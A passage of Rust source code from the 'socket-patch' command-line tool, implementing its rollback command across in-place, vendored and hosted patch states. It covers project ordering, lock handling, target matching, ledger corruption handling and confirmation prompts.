/// first directory is unwound ([`earlier_gem_pins`]).
async fn roll_back_projects(
    args: RollbackArgs,
    below: crate::commands::projects_below::Below,
    here: bool,
) -> i32 {
    use crate::commands::projects_below::{heading, CWD_NAME};
    // One question for the whole run, naming every directory it reaches;
    // each project's own run then asks nothing. As in a single project,
    // none for a preview or a `--preserve-state` run (they delete no local
    // state).
    let loud = !args.common.json && !args.common.silent;
    if !args.common.dry_run && !args.preserve_state {
        let prompt = format!(
            "Roll back every Socket patch in {} ({})?",
            below.covered(here),
            below.names()
        );
        if !crate::ui::confirm(&prompt, true, &args.common) {
            if loud {
                println!("{}", crate::ui::CANCELLED);
            }
            return 0;
        }
    }
    let dirs: Vec<(&str, GlobalArgs)> = here
        .then(|| (CWD_NAME, args.common.clone()))
        .into_iter()
        .chain(
            below
                .projects
                .iter()
                .map(|project| (project.shown.as_str(), project.common(&args.common))),
        )
        .collect();
    let total = plural(dirs.len(), "project directory", "project directories");
    let dirs = loaded_first(dirs).await;
    let mut code = 0;
    let mut failed: Vec<&str> = Vec::new();
    let mut previewed: Vec<PathBuf> = Vec::new();
    // Read before the first directory is unwound: see [`earlier_gem_pins`].
    let mut earlier: Vec<Vec<socket_patch_core::vex::discover::PatchedRef>> = Vec::new();
    for (_, common) in &dirs {
        earlier.push(earlier_gem_pins(common).await);
    }
    for ((shown, mut common), earlier_gem_pins) in dirs.into_iter().zip(earlier) {
        if loud {
            println!("{}", heading(shown));
        }
        common.yes = true;
        let root = common.project_root();
        let child = RollbackArgs {
            targets: Vec::new(),
            common,
            preserve_state: args.preserve_state,
        };
        let notes = BelowNotes {
            previewed: previewed.clone(),
            earlier_gem_pins,
            ..BelowNotes::default()
        };
        let project_code = Box::pin(run_project(child, notes)).await;
        if project_code != 0 {
            failed.push(shown);
        } else if args.common.dry_run {
            previewed.push(root);
        }
        code = code.max(project_code);
    }
    if failed.is_empty() {
        if loud {
            let done = if args.common.dry_run {
                "Would roll back"
            } else {
                "Rolled back"
            };
            println!("\n{done} {}.", below.covered(here));
        }
    } else if !args.common.json {
        // Errors print even under --silent.
        eprintln!(
            "Error: Rollback failed in {} of {total}: {}",
            failed.len(),
            failed.join(", ")
        );
    }
    code
}

/// The hosted pins a Bundler project holds before a run over several
/// directories unwinds any of them, when its manifest loads another
/// project's with `eval_gemfile`; none for any other project.
///
/// The loaded project is unwound first ([`loaded_first`]), which takes the
/// patch sources out of the manifest both projects read. A lock of
/// Bundler 2.2 or later still says which gem each source serves, in a
/// section per source. A lock of Bundler < 2.2 lists every source in one
/// section and leaves that to the manifest, so after the loaded project's
/// unwind this project's lock names patch sources that nothing ties to a
/// gem, and its own unwind would refuse them as contested wiring (#2955).
/// What the lock and the manifests said before the run is the tie. A
/// preview writes nothing, so it needs none.
async fn earlier_gem_pins(
    common: &GlobalArgs,
) -> Vec<socket_patch_core::vex::discover::PatchedRef> {
    use socket_patch_core::patch::redirect::upstream::gem_loaded_project_roots;
    use socket_patch_core::vex::discover::WiringMode;
    let root = common.project_root();
    if common.dry_run
        || !crate::commands::project_state_in_scope(common)
        || gem_loaded_project_roots(&root).await.is_empty()
    {
        return Vec::new();
    }
    let discovery = crate::commands::discover_wiring(common, &root).await;
    let pins = discovery.refs.into_iter().chain(discovery.shadowed);
    pins.filter(|pin| {
        pin.mode == WiringMode::Hosted && Ecosystem::from_purl(&pin.purl) == Some(Ecosystem::Gem)
    })
    .collect()
}

/// `dirs` with each Bundler project after the ones in `dirs` whose
/// manifest it loads with `eval_gemfile`, and otherwise in the order
/// given. Of two projects that load each other, the first in `dirs` runs
/// after the other: neither order has every loaded manifest unwound.
async fn loaded_first(dirs: Vec<(&str, GlobalArgs)>) -> Vec<(&str, GlobalArgs)> {
    use socket_patch_core::patch::redirect::upstream::gem_loaded_project_roots;
    let real = |dir: &Path| std::fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
    let roots: Vec<PathBuf> = dirs
        .iter()
        .map(|(_, common)| real(&common.project_root()))
        .collect();
    let mut loads: Vec<Vec<usize>> = Vec::with_capacity(dirs.len());
    for root in &roots {
        let loaded = gem_loaded_project_roots(root).await;
        let loaded: Vec<PathBuf> = loaded.iter().map(|dir| real(dir)).collect();
        loads.push(
            (0..roots.len())
                .filter(|&at| roots[at] != *root && loaded.contains(&roots[at]))
                .collect(),
        );
    }
    // Depth first, each directory after what it loads; one already on the
    // way (a cycle) is not waited for.
    fn place(at: usize, loads: &[Vec<usize>], seen: &mut [bool], order: &mut Vec<usize>) {
        if std::mem::replace(&mut seen[at], true) {
            return;
        }
        for &loaded in &loads[at] {
            place(loaded, loads, seen, order);
        }
        order.push(at);
    }
    let mut seen = vec![false; dirs.len()];
    let mut order = Vec::with_capacity(dirs.len());
    for at in 0..dirs.len() {
        place(at, &loads, &mut seen, &mut order);
    }
    let mut dirs: Vec<Option<(&str, GlobalArgs)>> = dirs.into_iter().map(Some).collect();
    order.into_iter().filter_map(|at| dirs[at].take()).collect()
}

/// Roll back the project at `--cwd`. `below` is what the run says about
/// the patched project directories below it (see [`run`]).
async fn run_project(args: RollbackArgs, below: BelowNotes) -> i32 {
    apply_env_toggles(&args.common);

    // Classify targets up front: the glob validation is a pre-network
    // usage check.
    let mut identifiers: Vec<Target> = Vec::new();
    let mut path_patterns: Vec<String> = Vec::new();
    for token in &args.targets {
        match classify_target(token) {
            RollbackTarget::Identifier(id) => identifiers.push(id),
            RollbackTarget::PathGlob(p) => path_patterns.push(p),
        }
    }

    // An unparseable glob is a usage error — same exit-2 shape as scan's
    // self-enforced usage errors.
    let path_scope = match crate::path_scope::PathScope::parse(&path_patterns) {
        Ok(s) => s,
        Err(e) => {
            // Like emit_rollback_error: JSON keeps the verbatim message,
            // only the human stderr line is sentence-cased.
            let message = if args.common.json {
                e.to_string()
            } else {
                crate::ui::sentence_case(&e.to_string())
            };
            return crate::json_envelope::usage_error(
                crate::json_envelope::Command::Rollback,
                args.common.json,
                args.common.dry_run,
                "path_glob_invalid",
                &message,
            );
        }
    };

    // The run's API client is built only if a before-blob must be
    // downloaded (see `RunApiClient`): a rollback that restores from disk
    // pays no config read, stderr advisory or org-slug round-trip. Until
    // then telemetry's route comes from the credentials alone.
    let api_client = RunApiClient::new();
    let telemetry = args.common.telemetry_auth_for(&api_client);

    let manifest_path = args.common.resolved_manifest_path();
    let cwd = args.common.cwd.clone();
    // The project state — vendor ledger, its artifacts, the lockfiles'
    // hosted pins and vendor references — belongs to the manifest's project
    // (#745): with `--manifest-path` into another project, rollback unwinds
    // THAT project's state, under that project's apply lock, and never
    // touches `--cwd`'s. Installed copies are still found from `--cwd`.
    let ledger_root = args.common.project_root();

    // ── state discovery ─────────────────────────────────────────────────
    // Rollback infers what to undo from three sources: the manifest
    // (in-place/agent patches), the vendor ledger (vendored patches), and
    // the lockfiles themselves (hosted pins — v5 hosted mode keeps no
    // ledger). A missing manifest is not fatal when either holds work.
    //
    // Only cheap EXISTENCE probes happen before the lock (they decide the
    // truly-empty error path, which never locks: acquiring would create
    // `.socket/` only for the guard's drop to prune it again, and a bare
    // project must never see the directory flicker). The stores
    // themselves are LOADED UNDER the apply lock below: this run persists
    // mutated clones of the ledgers, so a pre-lock snapshot could clobber
    // a concurrent run's writes with stale state.
    //
    // Under global scope the project's hosted pins and vendor ledger are
    // not this run's to unwind (see `project_state_in_scope`): a global
    // rollback restores the global copies and their manifest records only.
    let project_state = crate::commands::project_state_in_scope(&args.common);
    // Only a missing file is "no manifest"; one rollback cannot even stat
    // fails like the load below, not as "Manifest not found" (#998).
    let manifest_missing = match manifest_exists(&manifest_path).await {
        Ok(present) => !present,
        Err(e) => {
            let err = crate::json_envelope::manifest_load_error(&manifest_path, &e);
            track_unstarted(&args, &err.code, e.to_string(), &telemetry).await;
            emit_rollback_error(
                args.common.json,
                args.common.dry_run,
                &err.code,
                &err.message,
            );
            return 1;
        }
    };
    // Only a missing ledger is "no ledger": with one that cannot even be
    // stat'd the run goes on, and its first read under `.socket/vendor/`
    // (the lock's journal check, else the load below) reports the failure.
    let vendor_ledger_exists = project_state
        && !matches!(
            tokio::fs::try_exists(ledger_root.join(".socket/vendor/state.json")).await,
            Ok(false)
        );
    // The hosted pins the lockfiles wire (read-only discovery; the restore
    // re-reads every file under the lock before it writes).
    let hosted_inventory = if project_state {
        crate::commands::hosted_inventory_after(&args.common, &ledger_root, &below.earlier_gem_pins)
            .await
    } else {
        Default::default()
    };
    // Leftover `resolutions` selectors (#1203) unwind like pins: the
    // restore retires them from the manifest.
    let hosted_pins: Vec<HostedPin> = hosted_inventory.unwindable();

    if manifest_missing && !vendor_ledger_exists && hosted_pins.is_empty() {
        // Hosted wiring the lockfiles name but cannot attribute is still
        // hosted state: refuse, naming it, instead of "Manifest not found".
        if let Some(refusal) = hosted_inventory.contested_refusal() {
            emit_rollback_error(
                args.common.json,
                args.common.dry_run,
                "hosted_wiring_contested",
                &refusal,
            );
            return 1;
        }
        // Only a pre-v5 hosted ledger left: no lockfile pins it any more,
        // so there is nothing to restore — retire the stale file (a wet run
        // only) instead of failing on the missing manifest.
        let legacy = ledger_root.join(socket_patch_core::patch::redirect::REDIRECT_STATE_REL);
        if project_state && tokio::fs::symlink_metadata(&legacy).await.is_ok() {
            let warning = retire_legacy_redirect_ledger(&args.common).await;
            if args.common.json {
                let mut env = Envelope::new(EnvelopeCommand::Rollback);
                env.dry_run = args.common.dry_run;
                if let Some((code, detail)) = &warning {
                    env.warn(code.clone(), detail.clone());
                }
                env.set_extra(
                    "legacyRedirectLedgerRemoved",
                    serde_json::json!(warning.is_none() && !args.common.dry_run),
                );
                println!("{}", env.to_pretty_json());
            } else if let Some((_, detail)) = &warning {
                eprintln!("Warning: {}", crate::ui::sentence_case(detail));
            } else if !args.common.silent {
                println!(
                    "{} the pre-v5 hosted ledger {}: no lockfile pins a hosted patch.",
                    if args.common.dry_run {
                        "Would remove"
                    } else {
                        "Removed"
                    },
                    socket_patch_core::patch::redirect::REDIRECT_STATE_REL
                );
            }
            return 0;
        }
        // Ledger-less but still wired? (a deleted/uncommitted state.json
        // with lockfiles still consuming `.socket/vendor/` artifacts: the
        // ledger holds the pre-vendor originals, so it must come back from
        // version control first.)
        let wired = if project_state {
            crate::commands::vendored_backend::repair::scan_vendor_references(&ledger_root).await
        } else {
            Default::default()
        };
        if !wired.is_empty() {
            emit_rollback_error(
                args.common.json,
                args.common.dry_run,
                "vendor_ledger_missing",
                "lockfiles still reference .socket/vendor/ artifacts but the vendor ledger \
                 is missing — restore .socket/vendor/state.json from version control, then \
                 roll back (or restore the lockfiles with `git checkout -- <lockfile>`)",
            );
            return 1;
        }
        if args.common.json {
            let mut env = error_envelope(
                args.common.dry_run,
                EnvelopeError::new("manifest_not_found", "Manifest not found"),
            );
            env.set_extra(
                "path",
                serde_json::json!(manifest_path.display().to_string()),
            );
            env.warnings
                .extend(below.unmatched(&args.common).await.warnings());
            println!("{}", env.to_pretty_json());
        } else {
            // Errors print even under --silent ("errors only", never
            // "nothing"): exit 1 with no message would be undiagnosable.
            eprintln!(
                "Error: {}",
                crate::ui::no_patches_message("roll back", &args.common)
            );
            below.unmatched(&args.common).await.print();
        }
        return 1;
    }

    // Serialize against concurrent socket-patch runs targeting the
    // same `.socket/` directory. See
    // `socket_patch_core::patch::apply_lock`.
    let socket_dir = crate::args::socket_dir_of(&manifest_path, &cwd);
    let lock = match acquire_or_emit(
        &socket_dir,
        EnvelopeCommand::Rollback,
        args.common.json,
        args.common.dry_run,
        Duration::from_secs(args.common.lock_timeout.unwrap_or(0)),
    ) {
        Ok(guard) => guard,
        Err(code) => return code,
    };
    // Held to the end of the run. What taking it did about an interrupted
    // run's commit is on stderr; this is the envelope's copy.
    let commit_recovery = crate::commands::lock_cli::commit_recovery_warning(&lock);

    // Load the state stores UNDER the lock (see the discovery note above),
    // each exactly once: the agent leg below receives the manifest and the
    // vendor-ownership key set instead of re-reading them.
    //
    // Under global scope the ledger is read only to keep the project's
    // vendored manifest records (see the cleanup below): no vendored leg
    // runs, and the ledger does not own the global copies, so the in-place
    // leg restores them, except the project's own NuGet install (#489).
    let loaded_vendor_state = socket_patch_core::vendor::load_state(&ledger_root).await;
    let project_vendored_keys: HashSet<PurlKey> = loaded_vendor_state
        .as_ref()
        .map(VendorState::purl_keys)
        .unwrap_or_default();
    let ledger_unreadable = loaded_vendor_state.is_err();
    let vendor_state_result = if project_state {
        loaded_vendor_state
    } else {
        Ok(VendorState::default())
    };
    let vendor_corrupt = vendor_state_result.is_err();
    // An unreadable ledger degrades to "nothing vendored" for the in-place
    // leg (its own containment is the `vendor_state_unreadable` exit below).
    let vendored_keys: HashSet<PurlKey> =
        crate::commands::vendor_owned_keys(&args.common, &project_vendored_keys).await;

    // ── scope resolution ────────────────────────────────────────────────
    let manifest = if manifest_missing {
        PatchManifest::new()
    } else {
        match read_manifest(&manifest_path).await {
            Ok(Some(m)) => m,
            Ok(None) => {
                // Deleted between the existence probe and the read.
                let msg = format!("Manifest not found at {}", manifest_path.display());
                track_unstarted(&args, "manifest_not_found", &msg, &telemetry).await;
                emit_rollback_error(
                    args.common.json,
                    args.common.dry_run,
                    "manifest_not_found",
                    &msg,
                );
                return 1;
            }
            Err(e) => {
                let msg = e.to_string();
                track_unstarted(
                    &args,
                    crate::json_envelope::manifest_load_error_code(&e),
                    &msg,
                    &telemetry,
                )
                .await;
                if args.common.json {
                    let err = crate::json_envelope::manifest_load_error(&manifest_path, &e);
                    println!(
                        "{}",
                        error_envelope(args.common.dry_run, err).to_pretty_json()
                    );
                } else {
                    eprintln!("Error: {}", crate::ui::sentence_case(&msg));
                }
                return 1;
            }
        }
    };
    let vendor_entries: Vec<(String, socket_patch_core::vendor::VendorEntry)> =
        match &vendor_state_result {
            Ok(s) => {
                let mut v: Vec<_> = s
                    .entries
                    .iter()
                    .map(|(k, e)| (k.clone(), e.clone()))
                    .collect();
                v.sort_by(|a, b| a.0.cmp(&b.0));
                v
            }
            Err(_) => Vec::new(),
        };
    let redirect_records: Vec<(String, String)> = hosted_pins
        .iter()
        .map(|pin| (pin.purl.clone(), pin.uuid.clone()))
        .collect();

    let ledgers = socket_patch_core::ledgers::Ledgers {
        manifest: Some(&manifest),
        vendor: vendor_state_result.as_ref().ok(),
        redirect: None,
    };
    // A slash-containing package name (composer `vendor/pkg`, a go module
    // path) is shaped like a path, but is a target first: one that selects
    // a recorded or hosted patch is an identifier, as in `get` and
    // `remove`; only otherwise is it a path glob.
    let (identifiers, path_scope) = {
        let mut identifiers = identifiers;
        let mut globs: Vec<String> = Vec::new();
        for raw in path_scope.raw() {
            let named = is_name_shaped_path(raw)
                .then(|| Target::parse(raw))
                .filter(|t| {
                    t.kind() == TargetKind::Name
                        && (!ledgers.matching(t).is_empty()
                            || redirect_records
                                .iter()
                                .any(|(purl, uuid)| t.matches_hosted_pin(purl, uuid)))
                });
            match named {
                Some(t) => identifiers.push(t),
                None => globs.push(raw.clone()),
            }
        }
        let path_scope =
            crate::path_scope::PathScope::parse(&globs).expect("a subset of the parsed patterns");
        (identifiers, path_scope)
    };

    let scoped = !identifiers.is_empty() || !path_scope.is_empty();

    // A lockfile still wired into a `.socket/vendor/` dir that the present
    // ledger does not own (a merge kept one side of state.json, #991) is a
    // patch this run cannot unwind: the pre-vendor originals lived in the
    // lost entry. An unscoped run promises to unwind everything, so it
    // refuses before writing, like the ledger-missing case above, instead
    // of reverting the rest and deleting the ledger around the wiring.
    if !scoped && project_state {
        if let Ok(state) = &vendor_state_result {
            if let Some(detail) = unledgered_vendor_wiring(&args.common, &ledger_root, state).await
            {
                track_unstarted(&args, "vendor_ledger_missing", &detail, &telemetry).await;
                emit_rollback_error(
                    args.common.json,
                    args.common.dry_run,
                    "vendor_ledger_missing",
                    &detail,
                );
                return 1;
            }
        }
    }

    // Identifier matching runs across ALL THREE stores; an identifier
    // matching nothing anywhere is the familiar exit-1 error.
    let mut manifest_scope: HashSet<String> = HashSet::new();
    let mut vendor_scope: HashSet<String> = HashSet::new();
    let mut hosted_scope: HashSet<String> = HashSet::new();
    if identifiers.is_empty() && path_scope.is_empty() {
        manifest_scope.extend(manifest.patches.keys().cloned());
        vendor_scope.extend(vendor_entries.iter().map(|(k, _)| k.clone()));
        hosted_scope.extend(redirect_records.iter().map(|(p, _)| p.clone()));
    }
    for id in &identifiers {
        // Hosted pins live in the lockfiles, not in a store: matched by the
        // target, or as another generation of a matched manifest key.
        let select = |id: &Target| {
            let found = ledgers.matching(id);
            let pins =
                socket_patch_core::ledgers::hosted_pins_matching(&hosted_pins, id, &found.manifest);
            (found, pins)
        };
        // A name reaching several packages by last segment (`core` →
        // `@angular/core` and `@babel/core`) is refused across every
        // store: `rollback` acts on one package per name, and only on the
        // one the check settled on (`lodash` beside `@types/lodash` is
        // `lodash` alone).
        let settled = {
            let (found, pins) = select(id);
            id.settle(
                found
                    .manifest
                    .iter()
                    .map(String::as_str)
                    .chain(found.vendor.iter().map(|(k, e)| e.ambiguity_purl(k, id)))
                    .chain(pins.iter().map(|pin| pin.purl.as_str())),
            )
        };
        let id = match settled {
            Ok(settled) => settled,
            Err(msg) => {
                track_unstarted(&args, "ambiguous_target", &msg, &telemetry).await;
                emit_rollback_error(
                    args.common.json,
                    args.common.dry_run,
                    "ambiguous_target",
                    &msg,
                );
                return 1;
            }
        };
        let (found, pins) = select(&id);
        let matched = !found.is_empty() || !pins.is_empty();
        manifest_scope.extend(found.manifest);
        vendor_scope.extend(found.vendor.into_iter().map(|(k, _)| k));
        hosted_scope.extend(pins.into_iter().map(|pin| pin.purl));
        if !matched {
            let hint = if matches!(id.kind(), TargetKind::Purl | TargetKind::Uuid) {
                String::new()
            } else {
                format!(" (to target a directory instead, use ./{id} or {id}/**)")
            };
            // In no store that could be read. A ledger that could not be
            // may hold it: its error then, not `patch_not_found`. Either
            // way the hint ends what is said about the target.
            let error = match &vendor_state_result {
                Err(e) => {
                    crate::json_envelope::vendor_ledger_load_error(e, Some(&id.to_string()), &hint)
                }
                Ok(_) => EnvelopeError::new(
                    "patch_not_found",
                    format!("No patch found matching identifier: {id}{hint}"),
                ),
            };
            track_unstarted(&args, &error.code, &error.message, &telemetry).await;
            if args.common.json {
                let mut env = error_envelope(args.common.dry_run, error);
                env.warnings
                    .extend(below.unmatched(&args.common).await.warnings());
                println!("{}", env.to_pretty_json());
            } else {
                eprintln!("Error: {}", crate::ui::sentence_case(&error.message));
                below.unmatched(&args.common).await.print();
            }
            return 1;
        }
    }

    // Path scoping: discover installed copies of every candidate purl and
    // select the purls with a copy under a matching path. Each pattern
    // must select something — an empty pattern is an error, protecting a
    // mistyped target from silently becoming an empty (or wrong) scope.
    if !path_scope.is_empty() {
        let mut candidates: Vec<String> = manifest.patches.keys().cloned().collect();
        candidates.extend(vendor_entries.iter().map(|(k, _)| k.clone()));
        candidates.extend(redirect_records.iter().map(|(p, _)| p.clone()));
        candidates.sort();
        candidates.dedup();
        let partitioned = partition_purls(&candidates, args.common.ecosystems.as_deref());
        let crawler_options = CrawlerOptions {
            cwd: cwd.clone(),
            global: args.common.global,
            global_prefix: args.common.global_prefix.clone(),
        };
        let discovered = crate::ecosystem_dispatch::find_package_paths_for_path_scope(
            &partitioned,
            &crawler_options,
            args.common.silent || args.common.json,
            None,
        )
        .await;
        // One single-pattern scope per raw pattern, compiled once (not per
        // discovered copy), so each pattern can be checked for a match.
        let singles: Vec<crate::path_scope::PathScope> = path_scope
            .raw()
            .iter()
            .map(|raw| {
                crate::path_scope::PathScope::parse(std::slice::from_ref(raw))
                    .expect("already parsed above")
            })
            .collect();
        let mut matched_patterns: HashSet<usize> = HashSet::new();
        let mut path_selected: HashSet<String> = HashSet::new();
        for (purl, paths) in &discovered {
            for path in paths {
                for (idx, single) in singles.iter().enumerate() {
                    if single.matches(&cwd, path) {
                        matched_patterns.insert(idx);
                        path_selected.insert(purl.clone());
                    }
                }
            }
        }
        if let Some(unmatched) = path_scope
            .raw()
            .iter()
            .enumerate()
            .find(|(idx, _)| !matched_patterns.contains(idx))
        {
            // The candidates left out the entries of a ledger that could
            // not be read, and the pattern may select one of them: the
            // ledger's error then, not `path_glob_no_match`.
            let error = match &vendor_state_result {
                Err(e) => crate::json_envelope::vendor_ledger_load_error(e, Some(unmatched.1), ""),
                Ok(_) => EnvelopeError::new(
                    "path_glob_no_match",
                    format!(
                        "path pattern matched no patched packages: {} (path targets select \
                         installed copies; patches for uninstalled packages are reachable by \
                         identifier or an unscoped rollback)",
                        unmatched.1
                    ),
                ),
            };
            track_unstarted(&args, &error.code, &error.message, &telemetry).await;
            emit_rollback_error(
                args.common.json,
                args.common.dry_run,
                &error.code,
                &error.message,
            );
            return 1;
        }
        for purl in &path_selected {
            if manifest.patches.contains_key(purl) {
                manifest_scope.insert(purl.clone());
            }
            for (key, entry) in &vendor_entries {
                if key == purl || &entry.base_purl == purl {
                    vendor_scope.insert(key.clone());
                }
            }
            if redirect_records.iter().any(|(p, _)| p == purl) {
                hosted_scope.insert(purl.clone());
            }
        }
    }

    // Records no crawler of this CLI can look for cannot be rolled back
    // here. They leave the scope, so the prompt does not count them and the
    // manifest cleanup keeps them (a newer CLI can still restore them), and
    // each is named: skipped for an unsupported ecosystem, failed for a key
    // that is not a purl.
    let unsupported = unsupported_keys(&args.common, &manifest_scope);
    manifest_scope.retain(|purl| !unsupported.iter().any(|(key, _)| key == purl));

    // `--ecosystems` narrows every leg. The agent engine scopes the
    // manifest side again internally; narrowing it here too keeps the
    // confirmation prompt's count honest (an npm-only manifest under
    // `-e pypi` has nothing to roll back, so there is nothing to confirm).
    let scope_before_eco_filter = manifest_scope.len() + vendor_scope.len() + hosted_scope.len();
    if let Some(ecosystems) = args.common.ecosystems.as_deref() {
        let manifest_purls: Vec<String> = manifest_scope.iter().cloned().collect();
        let in_eco: HashSet<String> = partition_purls(&manifest_purls, Some(ecosystems))
            .into_values()
            .flatten()
            .collect();
        manifest_scope.retain(|purl| in_eco.contains(purl));
        vendor_scope.retain(|key| {
            vendor_entries
                .iter()
                .find(|(k, _)| k == key)
                .is_some_and(|(_, e)| {
                    crate::commands::vendor::ecosystem_in_scope(&args.common, &e.ecosystem)
                })
        });
        hosted_scope.retain(|purl| {
            Ecosystem::from_purl(purl).is_some_and(|e| {
                crate::commands::vendor::ecosystem_in_scope(&args.common, e.cli_name())
            })
        });
    }

    // Corrupt-ledger containment: a corrupt store fails ONLY the legs that
    // need it; the agent leg still restores files (emergency restores are
    // never blocked by an unrelated corrupt ledger). Cleanup/GC also skip
    // fail-closed — ownership cannot be established.
    let previewed = below.previewed;
    let mut run_warnings: Vec<(String, String)> = below.left;
    if vendor_corrupt {
        run_warnings.push((
            "vendor_state_unreadable".into(),
            format!(
                "cannot read .socket/vendor/state.json: {} — the vendored leg, manifest \
                 cleanup, and GC were skipped",
                vendor_state_result
                    .as_ref()
                    .expect_err("checked corrupt above")
            ),
        ));
    }
    let (unsupported_skips, unsupported_warning) =
        match unsupported_ecosystem_report(&unsupported, "rolled back") {
            Some((events, warning)) => (events, Some(warning)),
            None => (Vec::new(), None),
        };
    run_warnings.extend(unsupported_warning.map(|w| (w.code, w.detail)));
    let invalid_keys: Vec<(String, String)> = unsupported
        .iter()
        .filter(|(_, kind)| *kind == UnsupportedKey::NotAPurl)
        .map(|(key, kind)| (key.clone(), kind.detail(key)))
        .collect();

    // ── confirmation ────────────────────────────────────────────────────
    // The default run deletes manifest entries, vendored artifacts, ledger
    // records, and unused blobs — prompt once, remove-style. Auto-accepted
    // under --yes/--json/non-TTY; skipped for previews and for
    // --preserve-state runs (which delete no local state).
    let has_work =
        !manifest_scope.is_empty() || !vendor_scope.is_empty() || !hosted_scope.is_empty();
    // Everything in scope was filtered out by `--ecosystems`: say so,
    // instead of the misleading "No patches in this project".
    let eco_filtered_everything = !has_work && scope_before_eco_filter > 0;
    if eco_filtered_everything && !args.common.json && !args.common.silent {
        println!(
            "No patches in scope for --ecosystems {}",
            args.common
                .ecosystems
                .as_deref()
                .unwrap_or_default()
                .join(",")
        );
    }
    // Uuid dirs under `.socket/vendor/` that no ledger entry owns (the
    // losing side of a git merge of two vendor runs, an interrupted run)
    // are local state too: a run with work sweeps the ones in its scope
    // after the vendored leg, as `vendor --revert` does (#1610). Path-glob
    // targets name installed copies, never an orphan.
    let sweep_orphans = has_work && project_state && !args.preserve_state && !ledger_unreadable;
    let orphan_in_scope = |unit: &socket_patch_core::vendor::path::SweptVendorDir| {
        crate::commands::vendor::ecosystem_in_scope(&args.common, &unit.eco)
            && (!scoped
                || identifiers
                    .iter()
                    .any(|id| crate::commands::vendor_orphans::orphan_in_target(id, unit)))
    };
    if has_work && !args.common.dry_run && !args.preserve_state {
        // The orphans the sweep would delete, for the prompt: the reverts
        // only shrink the ledger, so the pre-run ledger finds the same set.
        let orphans = match &vendor_state_result {
            Ok(state) if sweep_orphans => {
                crate::commands::vendor_orphans::sweep_orphan_vendor_dirs_where(
                    &ledger_root,
                    state,
                    true,
                    &orphan_in_scope,
                )
                .await
                .removed
                .len()
            }
            _ => 0,
        };
        // Compose only the clauses that apply, so a hosted-only run never
        // claims manifest entries it does not have.
        let prompt = rollback_prompt(
            manifest_scope.len(),
            vendor_scope.len(),
            hosted_scope.len(),
            orphans,
        );
        if !crate::ui::confirm(&prompt, true, &args.common) {
            if !args.common.json && !args.common.silent {
                println!("{}", crate::ui::CANCELLED);
            }
            return 0;
        }
    }

    // ── agent leg (in-place restore) ────────────────────────────────────
    // The "No patches in this project" line is for an unscoped run with
    // nothing to do anywhere: a hosted-/vendored-only project has work in
    // the other legs and is not "no patches". A manifest-less project, or
    // one whose scope `--ecosystems` filtered out entirely (announced
    // above), is not told its manifest is empty either.
    let selection = InnerSelection::Scope {
        purls: &manifest_scope,
        announce_empty: !scoped
            && !manifest_missing
            && !has_work
            && !eco_filtered_everything
            && unsupported.is_empty(),
        replacing: false,
    };
    let agent_leg = rollback_patches_inner(
        &args.common,
        &socket_dir,
        &manifest,
        &vendored_keys,
        selection,
        &superseded_by_hosted(&manifest, &hosted_pins),
        &api_client,
    )
    .await;
    // The agent leg built the client if it had blobs to download: from
    // here the run's events follow that client's route.
    let telemetry = args.common.telemetry_auth_for(&api_client);
    match agent_leg {
        Ok(RollbackOutcome {
            success: agent_success,
            results,
            vendored_skipped: vendored_excluded,
            not_installed,
            narrowed_out,
            aborted,
            warnings: agent_warnings,
            superseded,
        }) => {
            // Copies left alone without failing the run (an unconsumed
            // `~/.m2` copy: `gradle_m2_copy_not_restored`).
            run_warnings.extend(agent_warnings);
            // ── vendored leg ─────────────────────────────────────────────
            // The in-scope ledger entries: unwire the lockfiles and (by
            // default) delete the artifacts + drop the entries.
            // `--preserve-state` keeps artifacts and entries. Skipped
            // fail-closed when the ledger is unreadable.
            let mut vendored_leg = VendoredLegOutcome::default();
            let mut reverted_state: Option<VendorState> = None;
            if !vendor_corrupt && !vendor_scope.is_empty() {
                let mut vs = vendor_state_result
                    .as_ref()
                    .ok()
                    .cloned()
                    .unwrap_or_default();
                let mut keys: Vec<String> = vendor_scope.iter().cloned().collect();
                keys.sort();
                vendored_leg =
                    run_vendored_leg(&args.common, &keys, &mut vs, args.preserve_state).await;
                reverted_state = Some(vs);
            }

            // ── orphan vendored dirs (see `sweep_orphans`) ───────────────
            // A wired orphan is kept with a warning: deleting it would
            // break the next install.
            let ledger_now = reverted_state
                .as_ref()
                .or(vendor_state_result.as_ref().ok());
            if let Some(state) = ledger_now.filter(|_| sweep_orphans && !aborted) {
                let sweep = crate::commands::vendor_orphans::sweep_orphan_vendor_dirs_where(
                    &ledger_root,
                    state,
                    args.common.dry_run,
                    &orphan_in_scope,
                )
                .await;
                for unit in &sweep.still_wired {
                    let warning = crate::commands::vendor_orphans::orphan_still_wired(unit);
                    run_warnings.push((warning.code.to_string(), warning.detail));
                }
                for (unit, e) in &sweep.failed {
                    let warning = crate::commands::vendor_orphans::orphan_removal_failed(unit, e);
                    run_warnings.push((warning.code.to_string(), warning.detail));
                }
                if !args.common.json && !args.common.silent {
                    crate::commands::vendor_orphans::print_orphan_sweep(
                        args.common.dry_run,
                        &sweep,
                    );
                }
                vendored_leg.orphans_removed = sweep
                    .removed
                    .iter()
                    .map(crate::commands::vendor_orphans::orphan_removed_event)
                    .collect();
            }

            // ── hosted leg ───────────────────────────────────────────────
            let in_scope: Vec<HostedPin> = hosted_pins
                .iter()
                .filter(|pin| hosted_scope.contains(&pin.purl))
                .cloned()
                .collect();
            let hosted_leg =
                run_hosted_leg_after(&args.common, &in_scope, &api_client, &previewed).await;
            // An unscoped rollback promises to unwind EVERY hosted patch:
            // contested wiring it cannot restore fails the leg (a scoped run
            // names its own targets and leaves unrelated wiring alone).
            let contested = if scoped {
                None
            } else {
                hosted_inventory.contested_refusal()
            };
            if let Some(refusal) = &contested {
                if !args.common.json {
                    eprintln!("Error: {}", crate::ui::sentence_case(refusal));
                }
            }
            if hosted_leg.failed.is_empty() && contested.is_none() {
                if let Some(warning) = retire_legacy_redirect_ledger(&args.common).await {
                    run_warnings.push(warning);
                }
            }

            // ── manifest cleanup ─────────────────────────────────────────
            // The new default: entries whose state was fully undone leave
            // the manifest, and the now-unused blobs/archives are swept.
            // Fail-closed skips: --preserve-state, a blob-gate abort
            // (nothing was restored), and an unreadable vendor ledger
            // (ownership unknowable).
            let failed_purls: HashSet<String> = results
                .iter()
                .filter(|r| !r.success)
                .map(|r| r.package_key.clone())
                .collect();
            // A global run keeps the project's vendored records too: their
            // vendored state is not unwound, so dropping them would hand a
            // later `vendor` reconcile a revert with no backing record. An
            // unreadable ledger leaves that ownership unknowable either way.
            let cleanup_allowed = !args.preserve_state && !aborted && !ledger_unreadable;
